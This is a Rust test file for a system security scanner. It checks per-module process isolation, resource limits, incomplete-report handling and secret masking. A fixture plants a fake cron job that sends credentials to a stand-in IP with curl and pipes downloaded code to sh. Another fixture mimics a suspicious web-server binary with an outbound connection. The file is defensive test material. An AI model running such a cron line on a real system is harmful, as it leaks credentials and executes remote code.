//! Each module runs in a process of its own (the scanner itself, started again), with a memory and a
//! time limit, and a limit on what it may send back. A module whose process dies takes only its own
//! checks with it: the report keeps the other modules' findings, says that it is incomplete and which
//! module is missing, and no baseline is saved from it. Everything else is the same as when the
//! modules ran in the scanner's own process: hidden secrets, linked findings, notes and the inventory.
//!
//! A program of its own: it starts the scanner that cargo built for the tests.

use scanner::config::Config;
use scanner::report::Report;
use scanner::scan::{no_baseline_after_failed_steps, Stall, NOT_CHECKED};
use scanner::{run_scan, ModuleId, ScanOptions, SysRoot};
use std::path::{Path, PathBuf};
use std::time::Duration;

fn scanner_program() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_scanner"))
}

/// The self-test's made-up system, with secrets in a start file and in a command line.
fn fixture() -> tempfile::TempDir {
    let dir = tempfile::tempdir().expect("tempdir");
    scanner::sandbox::build_fixture(dir.path()).expect("fixture");
    let root = dir.path();
    std::fs::create_dir_all(root.join("etc/cron.d")).expect("mkdir");
    std::fs::write(
        root.join("etc/cron.d/backup"),
        "*/5 * * * * root curl -u admin:Hunter2Secret --data token=AbCdEf123456 http://198.51.100.7/x | sh\n",
    )
    .expect("cron");
    // the system's mount table: without one, each process that reads it says it could not (a scan in
    // one process reads it again only after a second, so its modules would say so less often)
    std::fs::create_dir_all(root.join("proc/self")).expect("mkdir");
    std::fs::write(root.join("proc/self/mountinfo"), "22 1 8:1 / / rw,relatime shared:1 - ext4 /dev/sda1 rw\n")
        .expect("mountinfo");
    dir
}

fn scan(root: &Path, opts: &ScanOptions) -> Report {
    run_scan(&SysRoot::new(root), &Config::default(), opts, &|_| {})
}

fn in_processes() -> ScanOptions {
    ScanOptions { module_program: Some(scanner_program()), ..ScanOptions::default() }
}

fn in_this_process() -> ScanOptions {
    ScanOptions { module_program: None, ..ScanOptions::default() }
}

/// The report as JSON, without what differs from one run to the next (times, durations).
fn comparable(report: &Report) -> serde_json::Value {
    let mut value = serde_json::to_value(report).expect("json");
    let object = value.as_object_mut().expect("object");
    for key in ["generated_at", "duration_ms", "processes_read_at"] {
        object.remove(key);
    }
    if let Some(modules) = object.get_mut("module_status").and_then(|m| m.as_array_mut()) {
        for module in modules {
            module.as_object_mut().expect("status").remove("duration_ms");
        }
    }
    value
}

/// A hacked web server's program (www-data, /var/www/html/a, of no package) connected to the
/// internet: proc_audit finds the program, net_proc the connection, each in a process of its own.
/// Together they are High.
#[test]
fn a_finding_that_needs_two_modules_data_is_judged_with_both_in_processes_of_their_own() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let write = |abs: &str, content: &[u8]| {
        let p = root.join(abs.trim_start_matches('/'));
        std::fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
        std::fs::write(p, content).expect("write");
    };
    write("/etc/passwd", b"root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n");
    write("/var/lib/dpkg/info/coreutils.list", b"/usr/bin/ls\n");
    write("/var/www/html/a", b"\x7fELF a program");
    write("/proc/700/stat", b"700 (a) S 1 700 700 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100 0 0\n");
    write("/proc/700/status", b"Name:\ta\nPPid:\t1\nUid:\t33 33 33 33\n");
    write("/proc/700/cmdline", b"/var/www/html/a\0");
    std::fs::create_dir_all(root.join("proc/700/fd")).expect("fd");
    std::os::unix::fs::symlink("/var/www/html/a", root.join("proc/700/exe")).expect("exe");
    std::os::unix::fs::symlink("socket:[1600]", root.join("proc/700/fd/3")).expect("socket");
    write(
        "/proc/net/tcp",
        b"header\n   0: 0F02000A:9C40 335A0E6A:01BB 01 00000000:00000000 00:00000000 00000000    33        0 1600 2 0 0\n",
    );
    let opts = ScanOptions { modules: vec![ModuleId::NetProc, ModuleId::ProcAudit], ..in_processes() };
    let report = scan(root, &opts);
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PROC-ODD-PLACE").collect();
    assert_eq!(found.len(), 1, "{found:?}");
    assert_eq!(found[0].severity, scanner::Severity::High);
    assert!(found[0].evidence.contains("connected to the internet: 106.14.90.51 port 443"), "{}", found[0].evidence);
}

#[test]
fn a_scan_in_a_process_per_module_reports_what_a_scan_in_one_process_does() {
    let dir = fixture();
    let one = scan(dir.path(), &in_this_process());
    let many = scan(dir.path(), &in_processes());
    assert!(one.findings.len() > 10, "the fixture gives findings: {}", one.findings.len());
    assert_eq!(comparable(&many), comparable(&one));
    // the secrets are hidden as before
    let text = serde_json::to_string(&many).expect("json");
    for secret in ["Hunter2Secret", "AbCdEf123456"] {
        assert!(!text.contains(secret), "{secret} is in the report");
    }
    assert!(many.findings.iter().any(|f| f.evidence.contains("<hidden>")), "a hidden value is shown as hidden");
    // findings of several modules are linked as before
    assert_eq!(
        many.findings.iter().filter(|f| f.part_of.is_some()).count(),
        one.findings.iter().filter(|f| f.part_of.is_some()).count()
    );
    assert!(many.incomplete().is_none(), "{:?}", many.incomplete());
}

/// Runs `stall` in place of `module`, in its own process, and checks that only that module is
/// missing.
fn only_this_module_is_lost(stall: Stall, adjust: impl Fn(&mut ScanOptions), outcome: &str, why: &str) {
    let lost = ModuleId::Updates;
    let dir = fixture();
    let mut opts = in_processes();
    opts.time.test_stalls = vec![(lost, stall)];
    adjust(&mut opts);
    let report = scan(dir.path(), &opts);
    let others = scan(
        dir.path(),
        &ScanOptions { modules: ModuleId::ALL.iter().copied().filter(|m| *m != lost).collect(), ..in_processes() },
    );
    // the other modules' findings are all there
    let titles = |r: &Report| {
        let mut t: Vec<String> =
            r.findings.iter().filter(|f| f.module != lost.id()).map(|f| format!("{} {}", f.rule, f.title)).collect();
        t.sort();
        t
    };
    assert_eq!(titles(&report), titles(&others), "{stall:?}");
    assert!(!report.findings.is_empty());
    // the report says it is incomplete, and which module is missing
    let status = report.module_status.iter().find(|s| s.module == lost.id()).expect("status of the lost module");
    assert_eq!(status.outcome, outcome, "{stall:?}: {status:?}");
    assert!(status.gaps.iter().any(|g| g.contains(why)), "{stall:?}: {:?}", status.gaps);
    let incomplete = report.incomplete().unwrap_or_default();
    assert!(incomplete.contains(lost.id()), "{stall:?}: {incomplete}");
    assert!(report.notes.iter().any(|n| n.starts_with(lost.id()) && n.contains(why)), "{stall:?}: {:?}", report.notes);
    assert!(!report.modules.iter().any(|m| m == lost.id()));
    // and no baseline is made from it
    let held = no_baseline_after_failed_steps(&report).unwrap_or_default();
    assert!(held.contains(lost.id()), "{stall:?}: {held}");
}

#[test]
fn a_module_whose_process_crashes_is_the_only_one_missing() {
    only_this_module_is_lost(Stall::Abort, |_| {}, "failed", "its process ended without a result");
}

#[test]
fn a_module_that_uses_more_than_its_memory_is_the_only_one_missing() {
    only_this_module_is_lost(
        Stall::Memory,
        |opts| opts.time.test_module_memory = Some(256 << 20),
        "failed",
        "its process ended without a result",
    );
}

#[test]
fn a_module_that_sends_back_too_much_is_the_only_one_missing() {
    only_this_module_is_lost(
        Stall::Flood,
        |opts| opts.time.test_module_output = Some(1 << 20),
        "failed",
        "sent back more than 1 MiB",
    );
}

#[test]
fn a_module_that_never_ends_is_stopped_at_its_time_limit_and_the_scan_goes_on() {
    only_this_module_is_lost(
        Stall::Never,
        |opts| opts.time.test_times = Some((Duration::from_secs(3), Duration::from_secs(2))),
        NOT_CHECKED,
        "did not end within its time limit",
    );
}

#[test]
fn without_a_module_program_the_modules_run_in_the_scanners_own_process() {
    // the library's default: a program that uses it says which program runs the modules
    assert_eq!(ScanOptions::default().module_program, None);
}

/// The sandbox's properties for memory (`MemoryMax=`, `OOMPolicy=`), as `-p` arguments.
fn sandbox_memory() -> Vec<String> {
    let properties: Vec<String> = scanner::helper::sandbox_properties(scanner::helper::Mode::Read)
        .into_iter()
        .filter(|p| p.starts_with("MemoryMax=") || p.starts_with("OOMPolicy="))
        .collect();
    assert_eq!(properties.len(), 2, "{properties:?}");
    properties
}

/// This test program again, under `systemd-run --user` with `properties` and no swap, running only
/// the scan of [`a_scan_whose_module_takes_more_than_the_sandboxs_memory`]. `None`: there is no
/// user manager to run it under (CI).
#[allow(clippy::disallowed_methods)] // a test that starts systemd-run and itself
fn in_a_unit(properties: &[String]) -> Option<(bool, String)> {
    let probe = std::process::Command::new("systemd-run")
        .args(["--user", "--quiet", "--wait", "--collect", "true"])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status();
    if !probe.is_ok_and(|s| s.success()) {
        return None;
    }
    let here = std::env::current_exe().expect("this program");
    let mut command = std::process::Command::new("systemd-run");
    command.args(["--user", "--quiet", "--wait", "--pipe", "--collect", "-p", "MemorySwapMax=0"]);
    for property in properties {
        command.args(["-p", property]);
    }
    command.args(["-E", "SCANNER_TEST_IN_A_UNIT=1"]);
    command.arg(&here).args([
        "--exact",
        "a_scan_whose_module_takes_more_than_the_sandboxs_memory",
        "--ignored",
        "--nocapture",
    ]);
    let done = command.output().expect("systemd-run");
    let text = String::from_utf8_lossy(&done.stdout).to_string() + &String::from_utf8_lossy(&done.stderr);
    Some((done.status.success(), text))
}

#[test]
#[ignore = "run by a_module_out_of_memory_in_the_sandbox_takes_only_itself, in a unit of its own"]
fn a_scan_whose_module_takes_more_than_the_sandboxs_memory() {
    if std::env::var_os("SCANNER_TEST_IN_A_UNIT").is_none() {
        return;
    }
    let max = sandbox_memory().iter().find_map(|p| p.strip_prefix("MemoryMax=").map(str::to_string)).expect("max");
    let gib: u64 = max.trim_end_matches('G').parse().expect("a size in G");
    let dir = fixture();
    let mut opts = in_processes();
    opts.time.test_stalls = vec![(ModuleId::Updates, Stall::Memory)];
    // more than the whole unit may have: the kernel kills the module's process for memory
    opts.time.test_module_memory = Some((gib + 1) << 30);
    let report = scan(dir.path(), &opts);
    let others =
        report.module_status.iter().filter(|s| s.module != ModuleId::Updates.id() && s.outcome != "failed").count();
    let lost = report.module_status.iter().any(|s| s.module == ModuleId::Updates.id() && s.outcome == "failed");
    println!("SCAN-RESULT others {others} lost {lost}");
}

#[test]
fn a_module_out_of_memory_in_the_sandbox_takes_only_itself() {
    // with the sandbox's own properties the scan ends, with every other module in the report
    let Some((ended, text)) = in_a_unit(&sandbox_memory()) else {
        eprintln!("no systemd user manager here: the scan in a unit of its own is tried where there is one");
        return;
    };
    let others = ModuleId::ALL.len() - 1;
    assert!(ended && text.contains(&format!("SCAN-RESULT others {others} lost true")), "{text}");
    // with systemd's default the whole unit is stopped, and nothing is reported
    let stop: Vec<String> = sandbox_memory()
        .into_iter()
        .map(|p| if p.starts_with("OOMPolicy=") { "OOMPolicy=stop".into() } else { p })
        .collect();
    let (ended, text) = in_a_unit(&stop).expect("the same user manager");
    assert!(!ended && !text.contains("SCAN-RESULT"), "{text}");
}
